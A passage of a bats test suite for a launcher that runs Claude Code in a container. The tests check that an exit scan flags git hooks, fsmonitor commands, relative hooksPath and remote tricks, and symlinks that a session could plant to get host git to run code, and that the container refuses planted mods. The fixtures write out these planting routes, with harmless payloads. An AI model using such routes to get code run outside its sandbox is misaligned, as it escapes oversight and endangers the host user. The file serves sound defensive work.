    [ "$(_snap_unq "$(printf '%q' "$s")")" = "$s" ]
  done
  run ! _snap_unq "$(printf '%q' "new
line")"
  run ! _snap_unq "$sq$sq"
  run ! _snap_unq "a$bs"
}

@test "exit scan Q-094: a removed git dir pairs only with the .git that pointed at it" {
  scan_repo
  std_wt agent-a
  std_wt agent-b
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  # agent-a's git dir gone (its .git file stays), agent-b's .git gone (its git
  # dir stays): one of each record, but not one worktree.
  rm -rf "$SCAN_WS/.git/worktrees/agent-a"
  rm "$SCAN_WS/.claude/worktrees/agent-b/.git"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"- dotgit $SCAN_WS/.claude/worktrees/agent-b/.git "* ]]
}

@test "exit scan Q-094: large snapshots under pipefail neither lose the note nor skip the W refusal" {
  scan_repo
  local before after pad
  before="$(git_exec_snapshot "$SCAN_WS")"
  std_wt agent-x
  after="$(git_exec_snapshot "$SCAN_WS")"
  # Records sorted after the ones matched, in both snapshots, well past a pipe buffer.
  pad="$(printf 'F\tzz\t/p/%s\tmissing\n' $(seq 40000))"$'\n'   # one printf: a loop costs ~16 s under bats
  set -o pipefail
  run scan_std_worktrees "$SCAN_WS" "$before"$'\n'"$pad" "$after"$'\n'"$pad"
  [ "$status" -eq 0 ]
  run scan_std_worktrees "$SCAN_WS" "$before"$'\n'"${pad//F$'\t'zz/W$'\t'zz}" "$after"$'\n'"${pad//F$'\t'zz/W$'\t'zz}"
  [ "$status" -eq 1 ]
}

@test "exit scan Q-094: a private dir git would also accept (commondir variants, hooks, config, links) warns" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  std_wt agent-x
  local v
  for v in "$SCAN_WS/.git"$'\n' $'../../\n' $'../..\r\n' '../..'; do
    printf '%s' "$v" > "$STD_P/commondir"
    run git_exit_scan "$SCAN_WS" "$before"
    warns_listing_wt
  done
  printf '../..\n' > "$STD_P/commondir"
  for v in hooks config config.worktree info; do
    case "$v" in
      hooks) plant_hook "$STD_P/hooks" pre-commit ;;
      info) ln -s /etc "$STD_P/info" ;;
      *) git config --file "$STD_P/$v" core.fsmonitor "touch $TEST_TMPDIR/ran/fsm" ;;
    esac
    run git_exit_scan "$SCAN_WS" "$before"
    warns_listing_wt
    rm -rf "${STD_P:?}/$v"
  done
  # Back to git's layout: accepted (each case above was the only change).
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  no_ran
}

@test "exit scan Q-094: a .git file or back-pointer that is not git's own warns" {
  scan_repo
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  std_wt agent-x
  local dg v; dg="$(cat "$STD_WT/.git")"
  # A relative form (git accepts it), another repo, extra bytes, no newline.
  for v in $'gitdir: ../../../.git/worktrees/agent-x\n' "gitdir: $TEST_TMPDIR/other/.git"$'\n' "$dg"$'\n\n' "$dg"; do
    printf '%s' "$v" > "$STD_WT/.git"
    run git_exit_scan "$SCAN_WS" "$before"
    warns_listing_wt
  done
  printf '%s\n' "$dg" > "$STD_WT/.git"
  # The back-pointer: outside the checkout, another working tree, a .. route.
  for v in "$TEST_TMPDIR/elsewhere" "$SCAN_WS/.claude/other" "$SCAN_WS/.claude/../.claude/worktrees/agent-x"; do
    printf '%s/.git\n' "$v" > "$STD_P/gitdir"
    run git_exit_scan "$SCAN_WS" "$before"
    warns_listing_wt
  done
  rm "$STD_P/gitdir"; mkfifo "$STD_P/gitdir"   # must not block the scan
  run timeout 20 bash -c "source '$CONFIG_SRC/cc-isolated.sh'; git_exit_scan '$SCAN_WS' \"\$1\"" _ "$before"
  warns_listing_wt
  rm "$STD_P/gitdir"; printf '%s/.git\n' "$STD_WT" > "$STD_P/gitdir"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 0 ]
  rm "$STD_WT/.git"; mkdir "$STD_WT/.git"   # a directory, not a file
  run git_exit_scan "$SCAN_WS" "$before"
  warns_listing_wt
}

@test "exit scan Q-094: an odd name, an embedded repo, or a nested repo's worktree warns" {
  scan_repo
  make_repo "$TEST_TMPDIR/libsrc"
  git clone -q --bare "$TEST_TMPDIR/libsrc" "$SCAN_WS/vendor/lib.bare"
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  std_wt agent-x
  make_repo "$STD_WT/inner"
  run git_exit_scan "$SCAN_WS" "$before"
  warns_listing_wt
  rm -rf "$STD_WT/inner"
  # git keeps '+' in a worktree name (a space it turns into '-').
  git -C "$SCAN_WS" worktree add -q "$SCAN_WS/wts/agent+x" -b wt-plus
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ dotgit $SCAN_WS/wts/agent+x/.git "* ]]
  git -C "$SCAN_WS" worktree remove "$SCAN_WS/wts/agent+x"
  # Only worktrees of the checkout's own common dir are accepted.
  git -C "$SCAN_WS/vendor/lib.bare" worktree add -q "$SCAN_WS/nested"
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ dotgit $SCAN_WS/nested/.git "* ]]
}

@test "exit scan Q-094: a relative hooksPath, attributesFile or remote keeps a new worktree a finding" {
  # Git resolves these in the new worktree's own tree, which the scan never walked.
  local cfg before
  for cfg in "core.hooksPath .husky/_" "core.attributesFile .attrs" "remote.loc.url ./sub.git" \
      "remote.loc.url file://sub.git" "core.hooksPath $TEST_TMPDIR/abs-hooks" "branch.main.remote ." \
      "url...insteadOf https://x.invalid/" "url..insteadOf https://x.invalid/" "url..pushInsteadOf https://x.invalid/"; do
    rm -rf "$TEST_TMPDIR/proj"
    scan_repo
    # shellcheck disable=SC2086  # key and value, split on purpose
    git -C "$SCAN_WS" config $cfg
    before="$(git_exec_snapshot "$SCAN_WS")"
    std_wt agent-x
    run git_exit_scan "$SCAN_WS" "$before"
    case "$cfg" in *abs-hooks|*" .") [ "$status" -eq 0 ] ;; *) warns_listing_wt ;; esac
  done
  # The container path the scan accepts is where devcontainer.json mounts the checkout.
  grep -q "target=$GIT_EXIT_SCAN_CONTAINER_WS," "$CONFIG_SRC/devcontainer.json"
}

@test "exit scan Q-094: a session that leaves an agent worktree ends the launcher with claude's status and a note" {
  make_repo "$TEST_TMPDIR/proj"
  local ws; ws="$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)"
  session_stub "$ws" "git -C '$ws' worktree add -q '$ws/.claude/worktrees/agent-x' -b wt-x"
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  [[ "$output" == *"note: exit scan: only linked worktrees in git's standard layout changed (added: agent-x)."* ]]
  [[ "$output" != *"WARNING: this session changed"* ]]
}

@test "exit scan R6: a relative repo core.hooksPath is walked in a linked worktree present at launch" {
  # Q-168 rubric R6: husky's .husky/_ with an agent worktree already in the
  # checkout; git runs <worktree>/.husky/_/pre-commit on a commit there.
  scan_repo
  git -C "$SCAN_WS" config core.hooksPath .husky/_
  std_wt agent-x
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$STD_WT/.husky/_" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $STD_WT/.husky/_/pre-commit "* ]]
  no_ran
  # The same through an include in the repo config.
  rm -rf "$STD_WT/.husky"
  git -C "$SCAN_WS" config --unset core.hooksPath
  printf '[core]\n\thooksPath = .inc-hooks\n' > "$SCAN_WS/.git/inc.cfg"
  git -C "$SCAN_WS" config include.path inc.cfg
  before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$STD_WT/.inc-hooks" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $STD_WT/.inc-hooks/pre-commit "* ]]
  no_ran
  # An include named by an absolute path: its relative hooksPath still resolves
  # in the worktree.
  rm -rf "$STD_WT/.inc-hooks"
  git -C "$SCAN_WS" config include.path "$SCAN_WS/.git/inc.cfg"
  before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$STD_WT/.inc-hooks" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $STD_WT/.inc-hooks/pre-commit "* ]]
  no_ran
  # The file that includes it (x.cfg) is first met at depth 10 of an includeIf
  # chain git does not take, then through a plain include git does take.
  rm -rf "$STD_WT/.inc-hooks"
  local i
  for i in 1 2 3 4 5 6 7 8; do printf '[include]\n\tpath = a%d.cfg\n' $((i + 1)) > "$SCAN_WS/.git/a$i.cfg"; done
  printf '[include]\n\tpath = x.cfg\n' > "$SCAN_WS/.git/a9.cfg"
  printf '[include]\n\tpath = inc.cfg\n' > "$SCAN_WS/.git/x.cfg"
  git -C "$SCAN_WS" config --unset include.path
  git -C "$SCAN_WS" config 'includeIf.gitdir:/nomatch/.path' a1.cfg
  git -C "$SCAN_WS" config include.path x.cfg
  [ "$(git -C "$STD_WT" config core.hooksPath)" = .inc-hooks ]
  before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$STD_WT/.inc-hooks" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $STD_WT/.inc-hooks/pre-commit "* ]]
  no_ran
  # What a clean scan would have let through: host git runs the hook there.
  git -C "$STD_WT" -c commit.gpgsign=false commit -q --allow-empty -m x
  [ -e "$TEST_TMPDIR/ran/hook-pre-commit" ]
}

@test "exit scan A14: a relative remote URL, name and legacy URL are walked in a linked worktree present at launch" {
  # Q-168 rubric A14: ../x.git from the checkout is outside it, but from an
  # agent worktree it is <ws>/.claude/worktrees/x.git, where a session can plant
  # a repository whose hooks a push from the worktree runs.
  scan_repo
  git -C "$SCAN_WS" remote add up ../up.git
  git -C "$SCAN_WS" config branch.wt-agent-x.pushRemote ../pd.git
  mkdir -p "$SCAN_WS/.git/remotes"
  printf 'URL: ../leg.git\n' > "$SCAN_WS/.git/remotes/old"
  std_wt agent-x
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  local r
  for r in up pd leg; do
    git init -q --bare "$SCAN_WS/.claude/worktrees/$r.git"
    plant_hook "$SCAN_WS/.claude/worktrees/$r.git/hooks" "post-receive-$r"
    mv "$SCAN_WS/.claude/worktrees/$r.git/hooks/post-receive-$r" "$SCAN_WS/.claude/worktrees/$r.git/hooks/post-receive"
  done
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
  [ "$status" -eq 1 ]
  for r in up pd leg; do
    [[ "$output" == *"+ hook $SCAN_WS/.claude/worktrees/$r.git/hooks/post-receive "* ]]
  done
  no_ran
  # And host git agrees: each push from the worktree runs the planted hook.
  git -C "$STD_WT" push -q up HEAD:refs/heads/m 2>/dev/null
  git -C "$STD_WT" push -q 2>/dev/null
  git -C "$STD_WT" push -q old HEAD:refs/heads/m 2>/dev/null
  for r in up pd leg; do [ -e "$TEST_TMPDIR/ran/hook-post-receive-$r" ]; done
}

@test "exit scan R3: an embedded repo made with --separate-git-dir resolves a relative remote and hooksPath in its working tree" {
  # Q-168 rubric R3: the repo's config sits in the separate git dir, but git
  # resolves its relative paths in the working tree it runs in.
  scan_repo
  mkdir -p "$SCAN_WS/vendor"
  git init -q --separate-git-dir "$SCAN_WS/sgd" "$SCAN_WS/vendor/e"
  local e="$SCAN_WS/vendor/e"
  git -C "$e" config user.email t@example.com; git -C "$e" config user.name t
  echo y > "$e/g"; git -C "$e" add g; git -C "$e" -c commit.gpgsign=false commit -qm i
  git -C "$e" remote add o ./r3.git
  git -C "$e" config core.hooksPath .hk
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  # The remote half alone (main's scan walked <ws>/sgd/r3.git: status 0).
  git init -q --bare "$e/r3.git"
  plant_hook "$e/r3.git/hooks" post-receive
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $e/r3.git/hooks/post-receive "* ]]
  # The hooksPath half (closed by R6's per-entry walk; tested here).
  rm -rf "$e/r3.git"
  plant_hook "$e/.hk" pre-commit
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $e/.hk/pre-commit "* ]]
  no_ran
  git init -q --bare "$e/r3.git"
  plant_hook "$e/r3.git/hooks" post-receive
  git -C "$e" -c commit.gpgsign=false commit -q --allow-empty -m x
  git -C "$e" push -q o HEAD:refs/heads/m 2>/dev/null
  [ -e "$TEST_TMPDIR/ran/hook-pre-commit" ]
  [ -e "$TEST_TMPDIR/ran/hook-post-receive" ]
}

@test "exit scan A16: receive hooks under a relative core.hooksPath are walked in the pushed git dir" {
  # Q-168 rubric A16: receive-pack runs hooks from the git dir it pushes to (a
  # linked worktree's private one for a push to that worktree), so husky's
  # .husky/_ is <ws>/.git/.husky/_ for `git push .` or a push into the checkout.
  scan_repo
  git -C "$SCAN_WS" config core.hooksPath .husky/_
  std_wt agent-x
  local before; before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.git/.husky/_" pre-receive
  plant_hook "$STD_P/.husky/_" post-receive
  run git_exit_scan "$SCAN_WS" "$before"
  echo "$output"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.git/.husky/_/pre-receive "* ]]
  [[ "$output" == *"+ hook $STD_P/.husky/_/post-receive "* ]]
  no_ran
  git -C "$SCAN_WS" push -q . HEAD:refs/heads/q 2>/dev/null
  [ -e "$TEST_TMPDIR/ran/hook-pre-receive" ]
  git -C "$STD_WT" push -q . HEAD:refs/heads/q2 2>/dev/null
  [ -e "$TEST_TMPDIR/ran/hook-post-receive" ]
  # The same from YOUR global config's relative hooksPath.
  git -C "$SCAN_WS" config --unset core.hooksPath
  export GIT_CONFIG_GLOBAL="$TEST_TMPDIR/host.gitconfig"
  git config --global core.hooksPath .githooks
  before="$(git_exec_snapshot "$SCAN_WS")"
  plant_hook "$SCAN_WS/.git/.githooks" update
  run git_exit_scan "$SCAN_WS" "$before"
  [ "$status" -eq 1 ]
  [[ "$output" == *"+ hook $SCAN_WS/.git/.githooks/update "* ]]
  [ ! -e "$TEST_TMPDIR/ran/hook-update" ]
  git -C "$SCAN_WS" push -q . HEAD:refs/heads/q3 2>/dev/null
  [ -e "$TEST_TMPDIR/ran/hook-update" ]
}

@test "exit scan A14 caps: many agent worktrees do not multiply absolute remotes into the insteadOf caps" {
  # Only relative remotes are queued per working tree. Here 20 worktrees, an
  # absolute origin, one relative remote and 10 rules (one rewriting origin)
  # make 22 URLs: 220 pairs and 1 rewritten target. Queuing every remote per
  # worktree would make 42 URLs: 420 pairs and 21 targets, over the caps below.
  scan_repo
  git -C "$SCAN_WS" remote add origin https://github.com/o/r
  git -C "$SCAN_WS" remote add up ../up.git
  git -C "$SCAN_WS" config branch.main.remote origin
  git -C "$SCAN_WS" config url.git@github.com:.insteadOf https://github.com/
  local i
  for i in 1 2 3 4 5 6 7 8 9; do git -C "$SCAN_WS" config "url.https://m$i.invalid/.insteadOf" "https://x$i.invalid/"; done
  for i in $(seq 1 20); do git -C "$SCAN_WS" worktree add -q "$SCAN_WS/.claude/worktrees/w$i" -b "w$i"; done
  # shellcheck disable=SC2034  # read by _snap_pairs_ok / _snap_match (sourced)
  GIT_EXIT_SCAN_MAX_REWRITE_PAIRS=300 GIT_EXIT_SCAN_MAX_REWRITE_TARGETS=5
  run git_exec_snapshot "$SCAN_WS"
  [ "$status" -eq 0 ]
  # The relative remote is walked in each worktree (recorded as missing).
  for i in 1 20; do
    [[ "$output" == *"remote"$'\t'"$SCAN_WS/.claude/worktrees/w$i/../up.git"$'\t'"missing"* ]]
  done
  # Not vacuous: the cap is live at this scale (220 pairs > 200 fails closed).
  # shellcheck disable=SC2034  # read by _snap_pairs_ok (sourced)
  GIT_EXIT_SCAN_MAX_REWRITE_PAIRS=200
  run git_exec_snapshot "$SCAN_WS"
  [ "$status" -eq 1 ]
  [[ "$output" == *"more than 200 remote URL and insteadOf rule pairs"* ]]
}

# --- The mod check at each launch (docs/working/research-2026-12-22-mod-gap-design.md, unit 2) ---

# mod_run <launch|probe> [STATUS [OUTPUT]]: run the launcher against a healthy container
# whose mod check prints OUTPUT and exits STATUS.
mod_run() {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/proj")"
  export STUB_IMAGE_HASH STUB_FP
  if [ $# -gt 1 ]; then export STUB_MOD_RC="$2" STUB_MOD_OUT="${3-}"; fi
  local args=()
  if [ "$1" = probe ]; then args=(--probe-only); fi
  run bash "$CONFIG_SRC/cc-isolated.sh" ${args[@]+"${args[@]}"} "$TEST_TMPDIR/proj"
}

assert_mods_passed() {
  [ "$status" -eq 0 ]
  # The wait is announced first; the script's own line, with its seconds, is passed on.
  [[ "$output" == *"Checking that Claude Code refuses mods"*"refused all four planted mods (1 s)"*"mod check passed ("*"Recorded config $(blessed_hash)"* ]]
  [ "$(cat "$(verified_path)")" = "$(blessed_hash)" ]
  # Once, by its full path, with no argument and no user switch (remoteUser is node).
  [ "$(grep -c cc-mod-check "$DC_LOG")" -eq 1 ]
  grep -Eq '^devcontainer exec --workspace-folder [^ ]+ --override-config [^ ]+ --id-label cc-project=[0-9a-f]+ /opt/claude-workflows/scripts/cc-mod-check\.sh$' "$DC_LOG"
}

# assert_mods_refused <headline>: refused, with the way forward, nothing recorded, no
# firewall re-run and no session. Status 1: the check's own 3 and 4 mean something else here.
assert_mods_refused() {
  local ws; ws="$(printf '%q' "$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)")"
  [ "$status" -eq 1 ]
  [[ "$output" == *"PROBE FAIL (mods): $1"* ]]
  [[ "$output" == *"cc-isolated --probe-only $ws && cc-isolated $ws"* ]]
  [[ "$output" == *'"DISABLE_AUTOUPDATER": "1"'*"devcontainer-config/devcontainer.json"*"devcontainer-config/install.sh"* ]]
  [[ "$output" == *"not starting Claude Code"* ]]
  [[ "$output" != *"mod check passed"* ]]
  [[ "$output" != *"Recorded config"* ]]
  [ ! -e "$(verified_path)" ]
  [ "$(grep -c cc-mod-check "$DC_LOG")" -eq 1 ]
  # Not `run ! grep`: it would replace the $output that the caller still reads.
  if grep -E 'init-firewall| claude( |$)' "$DC_LOG"; then return 1; fi
}

@test "mod check: a launch where mods are refused records the config and starts claude" {
  mod_run launch
  assert_mods_passed
  # The check comes before the session.
  [[ "$(grep -E 'cc-mod-check|claude$' "$DC_LOG")" == *cc-mod-check.sh$'\n'*" claude" ]]
}

@test "mod check: --probe-only where mods are refused records the config" {
  mod_run probe
  assert_mods_passed
}

@test "mod check: a launch where a mod loaded refuses" {
  mod_run launch 3 "cc-mod-check: claude 9.9.9 LOADED planted mods: flag"
  assert_mods_refused "a mod loaded (cc-mod-check.sh exit 3)"
}

@test "mod check: --probe-only where a mod loaded refuses" {
  mod_run probe 3 "cc-mod-check: claude 9.9.9 LOADED planted mods: flag"
  assert_mods_refused "a mod loaded (cc-mod-check.sh exit 3)"
}

@test "mod check: a launch that cannot tell refuses, shows the script's lines, and says no more" {
  mod_run launch 4 $'cc-mod-check: cannot tell: user(admitted, did not run)\033[2J\ncc-mod-check: way forward: run it once more'
  assert_mods_refused "could not tell whether mods are refused (cc-mod-check.sh exit 4)"
  [[ "$output" == *"admitted, did not run)?[2J"$'\n'"cc-mod-check: way forward: run it once more"* ]]
  [[ "$output" != *$'\033'* ]]
  [[ "$output" != *"a mod loaded"* ]]
  [[ "$output" != *"may still hold"* ]]
}

@test "mod check: --probe-only that cannot tell refuses" {
  mod_run probe 4 "cc-mod-check: cannot tell"
  assert_mods_refused "could not tell whether mods are refused (cc-mod-check.sh exit 4)"
}

@test "mod check: a launch judges the exit status, not the text (exit 1 with a passing line)" {
  mod_run launch 1 "cc-mod-check: claude 2.1.356 refused all four planted mods (1 s)"
  assert_mods_refused "could not tell whether mods are refused (cc-mod-check.sh exit 1)"
}

@test "mod check: a launch whose image lacks the script refuses, naming install.sh" {
  mod_run launch 127 "no such file"
  assert_mods_refused "the check script is missing or cannot run: run devcontainer-config/install.sh first (cc-mod-check.sh exit 127)"
}

@test "mod check: --probe-only whose image cannot run the script refuses" {
  mod_run probe 126 "permission denied"
  assert_mods_refused "the check script is missing or cannot run: run devcontainer-config/install.sh first (cc-mod-check.sh exit 126)"
}

@test "mod check: a re-bless during the check does not mark the new config verified" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  CC_CONFIG_HASH="$(blessed_hash)"
  # As a --bless in another terminal would, between the probe and the receipt.
  probe_mods() { echo 'more.example' >> "$CLAUDE_DEVC_CONFIG_DIR/egress/base.txt"; bless_manifest >/dev/null; }
  run finish_probe "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  [ "$(cat "$(verified_path)")" = "$CC_CONFIG_HASH" ]
  run is_verified_live
  [ "$status" -ne 0 ]
}

@test "mod check: a receipt that cannot be written refuses the launch and says so" {
  mkdir -p "$(verified_path)"
  mod_run launch
  [ "$status" -eq 1 ]
  [[ "$output" == *"ERROR: could not write $(verified_path)"*"not starting Claude Code"* ]]
  [[ "$output" != *"Recorded config"* ]]
  run ! grep -q ' claude$' "$DC_LOG"
}
